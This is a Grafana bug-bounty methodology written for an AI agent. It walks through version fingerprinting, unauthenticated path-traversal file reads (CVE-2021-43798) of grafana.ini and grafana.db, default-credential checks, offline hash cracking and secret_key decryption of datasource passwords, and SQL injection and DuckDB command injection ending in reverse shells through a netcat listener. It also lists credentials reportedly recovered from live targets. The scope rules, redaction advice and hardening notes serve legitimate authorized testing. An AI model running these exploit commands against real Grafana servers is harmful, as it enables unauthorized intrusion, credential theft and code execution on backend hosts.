---
technology: "Grafana"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
source: "field-grounded THIN (5 evidence files; see internal coverage ledger) + upstream-verified: NVD/Grafana CVE-2021-43798, Grafana advisory CVE-2024-9264, Grafana blog CVE-2025-4123, Grafana advisory CVE-2026-27876, Grafana configure-security/configure-grafana docs (secret_key default + AES-256-CFB datasource encryption, auth.anonymous default, admin_password default), Grafana HTTP API docs (datasource proxy, service accounts), grafana v8.3.0 source (PBKDF2 10000), 2026-12-02"
provenance: "corpus-grounded: 6 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; basis of this page summarized from the unit ledger. Enriched 2026-12-02 toward the fastapi-bug-bounty standard: added triage table, current-year CVE technique (CVE-2025-4123 client-path-traversal/open-redirect XSS+SSRF; CVE-2026-27876 sqlExpressions RCE), secret_key offline datasource decryption, config-level VULNERABLE/SECURE pairs, post-auth API enumeration surface, noise/scope discipline, verified CVE quick table, coverage-closeout falsifiable claims, and a References trail. Sources consulted: grafana.com security advisories + blog (CVE-2021-43798, CVE-2024-9264, CVE-2025-4123, CVE-2026-27876), grafana.com configure-grafana/configure-security + HTTP API docs, NVD, Debian/GitLab trackers."
last-refresh: 2026-12-02
---

Companion page: [[grafana|Grafana overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# Grafana Bug Bounty Methodology

**Scope:** Grafana OSS/Enterprise web app on 3000/tcp, standalone or containerized, anonymous/viewer/editor/admin access levels; the datasource proxy and its backends as lateral targets. **Out of scope:** the backends' own surfaces (mysql, postgres, elasticsearch pages), Grafana Loki/Mimir/Tempo agents (different attack surfaces), Grafana Cloud (vendor-side).

**Authorization:** presume written permission. Queries through the datasource proxy execute on production backends — bound enumeration, no destructive SQL. DESTRUCTIVE flags mark backend/state-mutating steps. Every technique below is single-request, low-volume, and evidence-oriented; the state-changing ones are gated explicitly.

## Where the money is (triage priority)

The Grafana attack surface forks on one question answered in Phase 1: **what version, and do you have a login?** The ranking below is the order to spend time in on a fresh target — the top three are where nearly every Grafana payout comes from, and all three terminate in *credentials to other systems*, not in Grafana itself.

| Priority | Class | Grafana shape | Gate | Typical severity |
|---|---|---|---|---|
| 1 | Unauth arbitrary file read | `/public/plugins/<id>/../` traversal (CVE-2021-43798) → `grafana.ini`, provisioning YAMLs, `grafana.db` | version 8.0.0-beta1–8.3.0 | Critical |
| 2 | Datasource credential harvest | `provisioning/datasources/*.yaml`, `grafana.db` `data_source` table, container env → backend logins | any read of Grafana state | High–Critical |
| 3 | Authenticated → backend RCE | datasource-panel SQLi → DBA → `COPY ... FROM PROGRAM`; SQL Expressions/DuckDB injection (CVE-2024-9264) | Viewer+ (login or anonymous) | Critical |
| 4 | Offline credential crack | `grafana.db` user table → PBKDF2 hashes → reused passwords; `secret_key`-default datasource secret decryption | file in hand | High (via reuse) |
| 5 | SQL Expressions RCE (current) | `sqlExpressions` toggle + Enterprise plugin chain (CVE-2026-27876) | editor/admin, feature on | Critical |
| 6 | Client path-traversal XSS + SSRF | open-redirect → frontend-plugin XSS; Image Renderer full-read SSRF (CVE-2025-4123) | anonymous enough; unpatched 11.2–12.0 | High |
| 7 | Default/weak/leaked login | `admin:admin`, reused `GF_SECURITY_ADMIN_PASSWORD`, leaked `grafana.ini` | login wall present | High (as foothold) |
| 8 | Authz bypass in newer builds | SSO-settings / folders-API / contact-point authz bypasses (2026 advisories) | varies by role | High |
| 9 | Snapshot / public-dashboard leak | panel data exported to shareable links without datasource access | Viewer+ | Medium |
| 10 | Info disclosure | `/api/health` version, `/api/frontend/settings`, verbose errors | unauth | Low–Info |

Phase 1 fingerprints; Phases 2–5 are where the payouts are; Phases 6–7 round out coverage and the report. Work them in order on a fresh target.

## Decision tree (one screen)

1. Version from login page / `/api/health` → 8.0.0-beta1–8.3.0 → Phase 2 unauth file read first (CVE-2021-43798).
2. Any working login (default/weak/leaked/anonymous) → Phase 3 → version 11.0.0+ → Phase 5 (CVE-2024-9264 if `duckdb` in PATH; CVE-2026-27876 if `sqlExpressions` toggle on with an Enterprise plugin).
3. Shell on adjacent host → Phase 4 (grafana.db on disk) — no CVE needed.
4. Version 11.2–12.0, no login → Phase 2b (CVE-2025-4123 client-path-traversal XSS / Image Renderer SSRF).
5. No version disclosure → Phase 1 fingerprints (headers, /api/health, login assets).

## Phase 1 — Fingerprinting

**Precondition:** a reachable 3000/tcp (or a reverse-proxied Grafana on 80/443). **Goal:** confirm Grafana, read the build, and fix the CVE fork before any auth attempt.

```bash
nmap -p3000 -sV 198.51.100.10                      # "Grafana http" service detection (observed)
ffuf -w subdomains.txt -u http://198.51.100.10 -H 'Host: FUZZ.example.com' -fs 0   # grafana vhosts (observed)
curl -s http://198.51.100.10:3000/api/health       # {"database":"ok",...} — unauth liveness
curl -s http://198.51.100.10:3000/login | grep -i version   # build info in page assets
```

Expected `/api/health` body on most builds — an **unauthenticated version disclosure**, the fastest fork input:

```json
{"commit":"<git-sha>","database":"ok","version":"11.2.0"}
```

Second unauth version source: `curl -s http://198.51.100.10:3000/api/frontend/settings | jq '.buildInfo'` returns `version`, `commit`, and `edition` (OSS vs Enterprise — Enterprise matters for the CVE-2026-27876 plugin chain) on many configurations. Cross-check it against the login page before trusting either.

Read: the login page title/`<title>Grafana</title>` and footer disclose the build (observed both from the login page itself and from the help icon). Port 3000 alone is NOT Grafana — Gitea, Node apps, LibreNMS squat the same port (adjudicated out in the ledger); require the branded login page or `/api/health` before claiming the surface.

**Decision point:**
- `version` in **8.0.0-beta1–8.3.0** → Phase 2 is almost certainly a file read; go there first, it is the highest-yield unauth primitive on the surface.
- `version` in **11.2.0–12.0.x** and unpatched → Phase 2b (CVE-2025-4123) is reachable without a login.
- `version` ≥ **11.0.0** with any login → Phase 5 SQL Expressions / DuckDB.
- No version, login wall only → Phase 3 auth fork.

**Evidence to capture:** the `/api/health` JSON (version string is the fork justification in the report), the login page screenshot with the version-bearing footer/help hover, and the `Server`/`X-Grafana-*` response headers.

## Phase 2 — Unauthenticated file read (CVE-2021-43798)

Applies to 8.0.0-beta1–8.3.0 (fixed 8.3.1/8.2.7/8.1.8/8.0.7). Plugin asset route, no session required:

```bash
curl --path-as-is \
  'http://198.51.100.10:3000/public/plugins/alertlist/../../../../../../../../etc/passwd'
curl --path-as-is \
  'http://198.51.100.10:3000/public/plugins/zipkin/../../../../../../../../var/lib/grafana/grafana.db' \
  --output grafana.db            # observed — 584k db straight down the traversal
```

Expected: a `200` with the raw file contents in the body (root:x:0:0 ... for `/etc/passwd`); a patched build returns `404`/`400` or a normalized path that never leaves the plugin root. A `200` with a non-empty body *is* the finding — no second request needed to prove it.

The file-read ladder, in field-observed yield order:

1. `/etc/grafana/grafana.ini` — `admin_password`, `secret_key`, and integration secrets (one live instance: `admin:messageInABottle685427`).
2. `/etc/grafana/provisioning/datasources/*.yaml` — backend credentials in cleartext (observed: `mysql.yaml` → `grafana:dontStandSoCloseToMe63221!` → direct MySQL login).
3. `/var/lib/grafana/grafana.db` — the SQLite itself (observed) → Phase 4.
4. `/etc/passwd`, service configs — impact corroboration for the report.

Pull `secret_key` from `grafana.ini` on the same pass you pull `admin_password` — it is the offline-decryption key for every datasource secret stored in `grafana.db` (Phase 4). If the operator left it at the shipped default `SW2YcwTIb9zpOOhoPsMm`, you decrypt datasource passwords without even cracking a hash.

`--path-as-is` (curl) is mandatory — path normalization in clients kills the `../` payload. Any shipped plugin slug works (`alertlist`, `zipkin`, `graph`, ...); enumerate plugin IDs from the login page's own asset requests if unsure. The traversal depth (`../` count) does not need to be exact — overshoot it; `../` past the filesystem root is clamped to root, so eight is safe for any install depth.

**Evidence to capture:** the single `curl --path-as-is` command and the first ~20 lines of the returned file (redact live secrets to the minimum that proves the read — e.g. show the `admin_password =` key with the value masked, plus the byte length). The credential is the report; capture it, then stop reading files you do not need.

## Phase 2b — Client path traversal → XSS and SSRF (CVE-2025-4123)

Current-year live technique for **11.2.0–12.0.x** (fixed 12.0.0+security-01, 11.6.1/11.5.4/11.4.4/11.3.6/11.2.9+security-01, 10.4.18+security-01). A client-side path traversal chained with an open redirect in the static file handler (`pkg/api/static/static.go` — the fix adds `path.Clean()` before building the redirect path) lets an attacker route a victim to a malicious host whose response is served as a Grafana **frontend plugin**, executing arbitrary JavaScript in the Grafana origin. Two properties make it worth a probe before you have any credentials:

- **No editor role required — anonymous access is enough.** If `[auth.anonymous] enabled = true`, the XSS fires for an unauthenticated victim.
- **Image Renderer turns it into full-read SSRF.** If the Grafana Image Renderer plugin is installed, the open redirect is abusable as a full-read server-side request forgery.

```bash
# Probe the open-redirect primitive (observe the Location header, do not weaponize against real users)
curl -sI --path-as-is \
  'http://198.51.100.10:3000/public/plugins/alertlist/../../../../../../../../../../some/redirect/path' | grep -i '^location:'
# Is the Image Renderer installed? (SSRF amplifier)
curl -s http://198.51.100.10:3000/api/frontend/settings | jq '.rendererAvailable'   # true = SSRF-capable
```

**Mitigation that defeats it even unpatched:** Grafana's default Content-Security-Policy `connect-src` directive blocks the JavaScript exfiltration leg. If CSP is enabled and default, the XSS is contained — note that in the report rather than claiming impact you cannot demonstrate. Where CSP is disabled (a common operator change) and the build is in range, this is a High.

**Evidence to capture:** the `Location` header proving the open redirect, `rendererAvailable: true` for the SSRF path, and the response headers showing whether `Content-Security-Policy` is present and default. For the XSS itself, a self-targeted PoC (your own browser, your own plugin host) — never fire a cross-user payload at real program users.

**DESTRUCTIVE / scope note:** XSS and SSRF against live users or internal infrastructure are state-touching. Demonstrate with a benign canary (a request to a canary host you control, an `alert(document.domain)` in your own session). Do not pivot the SSRF into the internal network beyond the single proof the program allows.

## Phase 3 — Auth fork

**Goal:** obtain *any* authenticated identity — Viewer is enough for Phase 5. The three live routes, in field-observed order:

- **Default/weak:** `admin:admin` (first-login change can be deferred/dismissed on misconfigured installs); password-spray the admin user with org-specific wordlists. `admin_user`/`admin_password` both default to `admin` (defaults.ini); the forced first-login change is the only thing standing between a fresh install and admin.
- **Anonymous access:** `[auth.anonymous] enabled` grants Viewer org_role without login (an adjacent observed case: a kiosk deployment) — a Viewer is enough for Phase 5 on 11.x and for datasource-panel SQLi. It is **off by default** (`enabled = false`, org `Main Org.`, role `Viewer`), so an anonymous Viewer is a misconfiguration you confirm by loading `/?orgId=1` or `/api/search` with no credentials and getting a `200` with dashboards.
- **Leaked:** `grafana.ini` (Phase 2), application env/config files, backups. Observed reuse rate is high — Grafana admin passwords reappear on host SSH (one deployment's `GF_SECURITY_ADMIN_PASSWORD` was reused by user enzo for SSH).

```bash
# anonymous-access confirmation (no token) — 200 + dashboard list = Viewer without login
curl -s http://198.51.100.10:3000/api/search?type=dash-db | jq 'length'
# default-cred check (single attempt, not a spray)
curl -s -XPOST http://198.51.100.10:3000/login -H 'Content-Type: application/json' \
  -d '{"user":"admin","password":"admin"}' -i | grep -iE 'grafana_session|"message"'
```

Expected: a successful login sets a `grafana_session` cookie and returns `{"message":"Logged in"}`; a failure returns `401` with `{"message":"Invalid username or password"}`. **Scope discipline:** a single default-credential attempt is reconnaissance; a password spray is explicitly rate-limited, low-volume, and program-permitted only. Never credential-stuff at scale.

**Evidence to capture:** for anonymous access, the no-credential `200` and the dashboard count; for a default-cred hit, the `Set-Cookie: grafana_session` line (value redacted) and the login JSON. Note the resulting `org_role`.

## Phase 4 — grafana.db (the offline crack)

With the file (traversal, disk shell — both observed: once via traversal, once via a readable `/opt/data/grafana.db`):

```bash
sqlite3 grafana.db 'select login,password,salt,rands from user;'
# hash format: PBKDF2-HMAC-SHA256 (v8.3.0 source: pbkdf2.Key(..., 10000, 32, sha256.New))
```

Convert to a cracker-friendly format (small Python script recomposing hex hash + salt + 10000 iterations — one engagement wrote exactly this; the grafana2hashcat script automates it) and run hashcat/john with rockyou-class wordlists. Both observed cracks recovered user passwords reused elsewhere. Also mine: `data_source` table (cleartext *or* encrypted backend creds), dashboard JSON (panel SQL, embedded URLs), `org`/`team` for user lists.

**The two offline wins from one file:**

1. **User-password crack** (`user` table) → reused passwords on SSH/other services (observed twice).
2. **Datasource-secret decryption** (`data_source.secure_json_data`, and in newer builds the `secrets`/`data_keys` tables). Grafana encrypts datasource secrets with **AES-256-CFB** keyed on `secret_key`. If `secret_key` is the shipped default `SW2YcwTIb9zpOOhoPsMm` (read from `grafana.ini` in Phase 2), you decrypt backend passwords directly — no hash cracking. Modern builds (envelope encryption via `data_keys`) still root the key hierarchy in `secret_key` when no KMS is configured, so a default `secret_key` + `grafana.db` is a full datasource-secret compromise.

```bash
sqlite3 grafana.db 'select name,type,secure_json_data from data_source;'   # ciphertext to decrypt with secret_key
```

**The config-level failure mode, as a pair.** The two decisions that make or break the offline crack live in `grafana.ini` and the provisioning YAMLs, not in code:

```ini
# VULNERABLE — shipped default secret_key + cleartext provisioning secret
# grafana.ini
[security]
secret_key = SW2YcwTIb9zpOOhoPsMm        ; default; anyone with grafana.db decrypts every datasource
```
```yaml
# provisioning/datasources/mysql.yaml — secret in cleartext, world-readable with the file
datasources:
  - name: prod-mysql
    type: mysql
    user: grafana
    secureJsonData:
      password: "dontStandSoCloseToMe63221!"   # cleartext on disk
```
```ini
# SECURE — unique key from env/secret store, secret never on disk in cleartext
# grafana.ini
[security]
secret_key = $__env{GF_SECURITY_SECRET_KEY}   ; unique per deployment, 32+ random bytes
```
```yaml
# provisioning/datasources/mysql.yaml — secret pulled from a file/secret manager at load
datasources:
  - name: prod-mysql
    type: mysql
    user: grafana
    secureJsonData:
      password: $__file{/run/secrets/mysql_password}   # or $__env{...}; never a literal
```

**Evidence to capture:** the `sqlite3` command and a redacted user-table row (login + hash prefix + salt length), the cracked-password → reuse chain if you proved it (which service accepted it), and — for datasource decryption — the `secret_key` value used (default vs custom) plus the recovered datasource username and a masked password. The credential is the report.

## Phase 5 — Authenticated surface → backends → RCE

**Precondition:** any identity from Phase 3 (Viewer suffices for the SQLi and DuckDB paths; editor/admin for the Enterprise-plugin chain). First map the surface through the HTTP API:

```bash
H='Authorization: Bearer <service-account-token>'   # or -b "grafana_session=<cookie>"
curl -s -H "$H" http://198.51.100.10:3000/api/datasources | jq '.[] | {id,uid,name,type}'   # every backend it holds
curl -s -H "$H" http://198.51.100.10:3000/api/search?type=dash-db | jq '.[].uid'            # dashboards → panel SQL
curl -s -H "$H" http://198.51.100.10:3000/api/org/users | jq '.[] | {login,role}'           # user list (needs org-admin)
```

The datasource list is the post-exploitation map: every entry is a credential Grafana holds and will attach when a panel runs. Queries flow through the proxy at `/api/datasources/proxy/uid/:uid/*` (and the typed query endpoint `/api/ds/query`).

- **Datasource panel SQLi:** saved-panel queries POST through the datasource proxy; capture the request (browser devtools, intercepting proxy) and replay into sqlmap (observed: `sqlmap -r r1 --dbms postgresql --batch` → stacked queries, `is-dba: true` → `COPY ... FROM PROGRAM` reverse shell as the DB server user). The injectable parameter is the panel's raw SQL/expression, submitted as a Viewer-or-higher user through `/api/ds/query`.

  ```sql
  -- VULNERABLE panel pattern — a dashboard template variable concatenated into raw SQL
  SELECT value FROM metrics WHERE host = '$host' ORDER BY time   -- $host = ' UNION SELECT ... --
  -- SECURE — template variables bound as parameters / constrained to a query-type var with an allowlist
  SELECT value FROM metrics WHERE host = ${host:sqlstring} ORDER BY time
  ```

- **SQL Expressions / DuckDB (CVE-2024-9264):** Grafana 11.0.0+ pre-fix (11.0.5/11.1.6/11.2.1 `+security-01`, plus the follow-on 11.0.6/11.1.7/11.2.2), any Viewer-or-higher; the experimental SQL Expressions backend passes unsanitized input to the `duckdb` CLI when that binary is in Grafana's PATH — command injection and file inclusion; blind-fire it (the feature is invisible in the GUI) with a public PoC pattern and a netcat listener (observed: uid=0 in the container, first attempt). **Prereq check:** DuckDB installed — `duckdb` is **not** on the PATH by default, so if absent the injection is inert. CVSS 9.4 (v4.0) / 9.9 (v3.1). Grafana removed SQL Expressions from OSS/Enterprise in the fix release — its presence at all dates the build.

- **SQL Expressions RCE, current-year (CVE-2026-27876):** a chained attack via the `sqlExpressions` feature toggle and a Grafana **Enterprise** plugin reaches RCE (CVSS 9.1; `PR:H` — editor/admin, not Viewer). Affected 11.6.0–11.6.14, 12.0.0–12.1.10, 12.2.0–12.2.8, 12.3.0–12.3.6, 12.4.0–12.4.2; **no v13 release is affected**; <11.6.0 unaffected. If `/api/frontend/settings` shows `edition: Enterprise` and the `sqlExpressions` toggle is on, this is the live path on modern builds. Check the feature-toggle state before firing:

  ```bash
  curl -s -H "$H" http://198.51.100.10:3000/api/frontend/settings | jq '.featureToggles.sqlExpressions, .buildInfo.edition'
  ```

- **Snapshot/public-sharing abuse:** snapshots and public dashboards export panel data without data source access — authenticated users can snapshot dashboards containing sensitive panel results to externally-shareable links. Check `/api/snapshots` and public-dashboard toggles on any org with sensitive panels (functionality-level risk; no CVE claimed).

- **Authz-bypass surface (2026 advisories, newer builds):** on current Grafana, the live bug class has shifted toward authorization bypasses — SSO-settings authorization bypass, folders-API privilege escalation, and alerting contact-point authorization bypass all shipped as 2026 High-severity advisories. On a patched-against-the-classics target, test role boundaries directly: a Viewer token against admin-only API routes (`/api/admin/*`, `/api/org/users` POST, SSO settings endpoints) and cross-folder object access by UID. A `200` where a `403` belongs is the finding.

- **DESTRUCTIVE note:** SQLi runs against production backends — use sqlmap's `--risk 1 --level 1` first; the COPY FROM PROGRAM class is RCE on the DB host. DuckDB and SQL-Expressions injection spawn processes on the Grafana host/container. Gate every one of these on explicit authorization and demonstrate with the minimum (a `whoami`/`id`, a single canary callback), never a full foothold you do not need for the report.

**Evidence to capture:** the captured panel request (`-r` file), the sqlmap one-liner and the `is-dba`/injected-query confirmation (redact backend data), the `id`/`uid` of the datasource abused, and for the DuckDB/Enterprise paths the feature-toggle state plus a single-command proof of execution (a canary callback to a host you control).

## Phase 6 — Post-exploitation (container era)

- `env` / `/proc/1/environ` in the Grafana container: `GF_SECURITY_ADMIN_USER`, `GF_SECURITY_ADMIN_PASSWORD`, and `GF_SECURITY_SECRET_KEY` (observed: `enzo:RioTecRANDEntANT!` → host SSH). The env is the fifth place datasource/admin secrets live, after `grafana.ini`, provisioning YAMLs, `grafana.db`, and the `secrets` table.
- `/usr/share/grafana` as cwd (observed) — grafana.db and provisioning copies inside the image; `/var/lib/grafana/plugins` for custom/signed-plugin review.
- Service-account tokens: mint a long-lived token via `POST /api/serviceaccounts/{id}/tokens` once you hold admin — useful as a stable, reportable foothold artifact (note it, then revoke it in cleanup).
- Escape paths: Docker socket mounts, host-mounted provisioning dirs, credential reuse on the host.

**Evidence to capture:** the env/`/proc` read showing the `GF_*` keys (masked values), the on-disk `grafana.db`/provisioning paths, and the specific credential-reuse pivot you proved (which host/service accepted the Grafana credential).

## Phase 7 — Defense and validation notes

- **Finding shape:** traversal screenshot + the read `grafana.ini` line; or datasource YAML creds + successful backend login; or grafana.db user-table dump + cracked password; or default-`secret_key` + decrypted datasource secret; or a single canary callback from a DuckDB/SQL-Expressions injection. The credential is the report.
- **Defender telemetry (note and avoid):** `/public/plugins/` 404 bursts with `../` runs, `grafana.db` read by non-service users, sqlmap-shaped panel queries in datasource proxy logs, duckdb processes spawned by grafana, open-redirect `Location` responses out of the static handler, bursts of `401` on `/login`.
- **Hardening:** patch past 8.3.1 / the 11.0.5+security-01 line / 12.0.0+security-01 (CVE-2025-4123) / the CVE-2026-27876 fix line; move data source creds to secret files/keystore (`$__file{}`/`$__env{}`); set a unique `secret_key`; restrict `[auth.anonymous]`; scrub cleartext from provisioning YAMLs; enable the default CSP; disable `sqlExpressions` and ensure `duckdb` is not on the service PATH; separate DB users per dashboard with read-only grants.

## Noise and scope discipline — what NOT to do at volume

- **No traversal fuzzing storms.** CVE-2021-43798 is a *known* primitive — one request per target file, from the ladder above. Do not spray hundreds of `../` depths or plugin slugs; one working slug and one overshoot depth prove it.
- **No credential stuffing.** A single default-credential attempt is recon. Password spraying is program-permitted, rate-limited, and low-volume only; never run a wordlist at speed against `/login`.
- **No destructive SQL through the proxy.** The datasource proxy runs on production backends. Bound enumeration, `--risk 1 --level 1`, read-only proofs. `COPY ... FROM PROGRAM`, `DROP`, writes — gated on explicit authorization, demonstrated with the minimum.
- **No live-user XSS or internal SSRF sweeps.** CVE-2025-4123 proofs are self-targeted (your browser, your canary host). The Image Renderer SSRF demonstrates with one request to a host you control — not an internal port scan.
- **Minimize data read.** Once a file-read or decryption proves the credential, stop. Redact secrets to the minimum that proves the finding; clean up any service-account tokens or snapshots you created.
- **One request, then observe.** Every DoS-adjacent probe (DuckDB spawns, large queries) is single-request with observation, never parallelized.

## Verified CVE quick table

Weighted to current-year advisories that define a live technique; pre-2025 entries are one-line context for the version fork. Fixed versions are the authoritative Grafana advisory strings — gate on them, not on aggregator snapshots.

| CVE | Affected | Problem (attacker view) | Fixed | Gate |
|---|---|---|---|---|
| **CVE-2026-27876** (CVSS 9.1) | 11.6.0–11.6.14, 12.0–12.1.10, 12.2–12.2.8, 12.3–12.3.6, 12.4–12.4.2 | RCE chaining the `sqlExpressions` toggle and a Grafana **Enterprise** plugin; `PR:H` | 11.6.14 / 12.1.10 / 12.2.8 / 12.3.6 / 12.4.2 (no v13 affected) | editor/admin + feature on |
| **CVE-2025-4123** (CVSS 7.6) | ~8.x through 11.2–12.0 | Client path traversal + open redirect → frontend-plugin **XSS**; full-read **SSRF** with Image Renderer; anonymous enough | 12.0.0 / 11.6.1 / 11.5.4 / 11.4.4 / 11.3.6 / 11.2.9 / 10.4.18 `+security-01` | unpatched + CSP off |
| **CVE-2024-9264** (CVSS 9.4 v4 / 9.9 v3.1) | 11.0.0–11.2.x | SQL Expressions passes input to `duckdb` CLI → command injection + file read; any Viewer+ | 11.0.5 / 11.1.6 / 11.2.1 (+ 11.0.6 / 11.1.7 / 11.2.2) `+security-01` | `duckdb` on PATH (not default) |
| CVE-2021-43798 | 8.0.0-beta1–8.3.0 | Unauthenticated arbitrary file read via `/public/plugins/<id>/../` traversal | 8.3.1 / 8.2.7 / 8.1.8 / 8.0.7 | version in range |

Beyond these, the 2026 advisory stream is dominated by **authorization bypasses** (SSO-settings bypass, folders-API privilege escalation, alerting contact-point bypass — all High) and dependency-driven DoS (HTTP/2 framing, zstd). On a target patched against the file-read and RCE classics, pivot to role-boundary testing (Phase 5) — the live bug class there is authz, not memory-safety.

## Coverage closeout — falsifiable claims

Frame coverage as claims you tried to *disprove* and could not. A claim attacked hard and left standing is evidence; a ticked checklist is not. For each, record the method, the payload, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unauthenticated request reads an arbitrary file | `/public/plugins/<id>/../` traversal returns 404/400 on every slug and depth (patched past 8.3.1) |
| The instance hands a session without credentials | `/api/search` and `/?orgId=1` return 401 with no cookie (`auth.anonymous` off) |
| A readable `grafana.db`/`grafana.ini` yields a usable credential | no cleartext secret in config/YAML, `secret_key` is non-default, user hashes resist the wordlist you are authorized to run |
| A Viewer-or-higher identity reaches a backend interpreter | panel SQL is parameterized/allowlisted, `sqlExpressions` is off, `duckdb` absent from PATH (Phases 4–5) |
| An anonymous/low-priv request triggers XSS or SSRF | build patched past the CVE-2025-4123 line, or default CSP present and `rendererAvailable:false` |
| A low-privilege token crosses a role boundary | admin-only API routes return 403 to a Viewer; cross-folder object access by UID is denied |
| Panel data leaves without datasource access | snapshots/public dashboards are disabled or carry no sensitive panels |

The claim you can rarely close from outside: whether `grafana.db`/provisioning files are readable *on disk* by an adjacent account — that is a host-filesystem property, provable only with a shell or the file in hand (Phase 4). Name it as a deployment requirement on the customer, not a property of the application.

## Appendix A — Tooling (named in prose)

- **nmap** — 3000 service detection (`Grafana http` banner).
- **ffuf** — vhost/subdomain discovery for grafana endpoints (observed).
- **curl** with `--path-as-is` — the CVE-2021-43798 traversal and the CVE-2025-4123 open-redirect probe (observed).
- **sqlite3 / sqlitebrowser** — grafana.db post-capture analysis (observed).
- **sqlmap** — datasource-panel SQLi against saved requests (observed).
- **hashcat / john** plus a PBKDF2 format converter — grafana.db user hashes (observed; grafana2hashcat automates the conversion).
- **a small AES-256-CFB decryptor** keyed on `secret_key` — datasource `secure_json_data` secrets (when `secret_key` is default/known).
- **jq** — parsing `/api/datasources`, `/api/search`, `/api/frontend/settings` for the surface map.
- **netcat** — listener for CVE-2024-9264 reverse shells and SQL-Expressions callbacks (observed).
- References: Grafana security advisories for CVE-2021-43798, CVE-2024-9264, CVE-2025-4123, and CVE-2026-27876; Grafana configure-security, configure-grafana, and HTTP API docs (upstream-verified for this page).

## Appendix B — Quick reference

```bash
# version → CVE fork
curl -s http://198.51.100.10:3000/api/health                         # {"version":"11.2.0",...}
curl -s http://198.51.100.10:3000/api/frontend/settings | jq '.buildInfo, .rendererAvailable'
# unauth file read (8.0.0-beta1–8.3.0)
curl --path-as-is 'http://198.51.100.10:3000/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini'
curl --path-as-is 'http://198.51.100.10:3000/public/plugins/zipkin/../../../../../../../../var/lib/grafana/grafana.db' --output grafana.db
# CVE-2025-4123 open-redirect / SSRF probe (11.2–12.0, CSP off)
curl -sI --path-as-is 'http://198.51.100.10:3000/public/plugins/alertlist/../../../../../../../../../some/path' | grep -i location
# db → hashes + datasource secrets
sqlite3 grafana.db 'select login,password,salt from user;'
sqlite3 grafana.db 'select name,type,secure_json_data from data_source;'   # decrypt with secret_key (default SW2YcwTIb9zpOOhoPsMm)
# anonymous-access + default-cred checks
curl -s http://198.51.100.10:3000/api/search?type=dash-db | jq 'length'
# authenticated SQLi (observed pattern)
sqlmap -r panel-request.txt --dbms postgresql --batch --risk 1 --level 1
# CVE-2024-9264 era: viewer login + duckdb-in-PATH check, then PoC → netcat -lvnp 9001
# CVE-2026-27876 era: edition=Enterprise + sqlExpressions toggle on
curl -s -H "$H" http://198.51.100.10:3000/api/frontend/settings | jq '.featureToggles.sqlExpressions, .buildInfo.edition'
```

## References

- Grafana security advisory, CVE-2021-43798 (unauthenticated path traversal, 8.0.0-beta1–8.3.0) — https://grafana.com/security/security-advisories/
- NVD, CVE-2021-43798 — https://nvd.nist.gov/vuln/detail/CVE-2021-43798
- Grafana security advisory, CVE-2024-9264 (SQL Expressions / DuckDB RCE) — https://grafana.com/security/security-advisories/cve-2024-9264/
- Grafana blog, CVE-2024-9264 critical fix (duckdb-in-PATH precondition, SQL Expressions removed from OSS/Enterprise) — https://grafana.com/blog/grafana-security-release-critical-severity-fix-for-cve-2024-9264/
- Debian tracker, CVE-2024-9264 (Viewer-or-higher) — https://security-tracker.debian.org/tracker/CVE-2024-9264
- GitLab advisory DB, CVE-2024-9264 (affected/fixed ranges) — https://advisories.gitlab.com/pkg/golang/github.com/grafana/grafana/CVE-2024-9264/
- Grafana blog, CVE-2025-4123 high-severity fix (client path traversal + open redirect → XSS; Image Renderer SSRF; default-CSP mitigation; fixed version list) — https://grafana.com/blog/2025/05/21/grafana-security-release-high-severity-security-fix-for-cve-2025-4123/
- NVD, CVE-2025-4123 — https://nvd.nist.gov/vuln/detail/CVE-2025-4123
- Grafana security advisory, CVE-2026-27876 (sqlExpressions + Enterprise plugin RCE; CVSS 9.1; fixed 11.6.14/12.1.10/12.2.8/12.3.6/12.4.2; no v13 affected) — https://grafana.com/security/security-advisories/cve-2026-27876/
- Grafana security advisories index (2026 authorization-bypass advisories: SSO settings, folders API, contact points) — https://grafana.com/security/security-advisories/
- Grafana docs, Configure Grafana (`admin_user`/`admin_password` defaults, `[auth.anonymous]` default off/Viewer, `secret_key`) — https://grafana.com/docs/grafana/latest/setup-grafana/configure-grafana/
- Grafana defaults.ini (shipped configuration defaults) — https://raw.githubusercontent.com/grafana/grafana/main/conf/defaults.ini
- Grafana docs, datasource secret encryption (AES-256-CFB keyed on `secret_key`; default `SW2YcwTIb9zpOOhoPsMm`) — https://grafana.com/docs/grafana/latest/setup-grafana/configure-security/
- Grafana docs, Data source HTTP API (`/api/datasources`, `/api/datasources/uid/:uid`, `/api/datasources/proxy/uid/:uid/*`) — https://grafana.com/docs/grafana/latest/developers/http_api/data_source/
- Grafana docs, Service accounts (`POST /api/serviceaccounts/{id}/tokens`) — https://grafana.com/docs/grafana/latest/administration/service-accounts/
- Grafana docs, Organization HTTP API (`/api/org/users`) — https://grafana.com/docs/grafana/latest/developer-resources/api-reference/http-api/org/
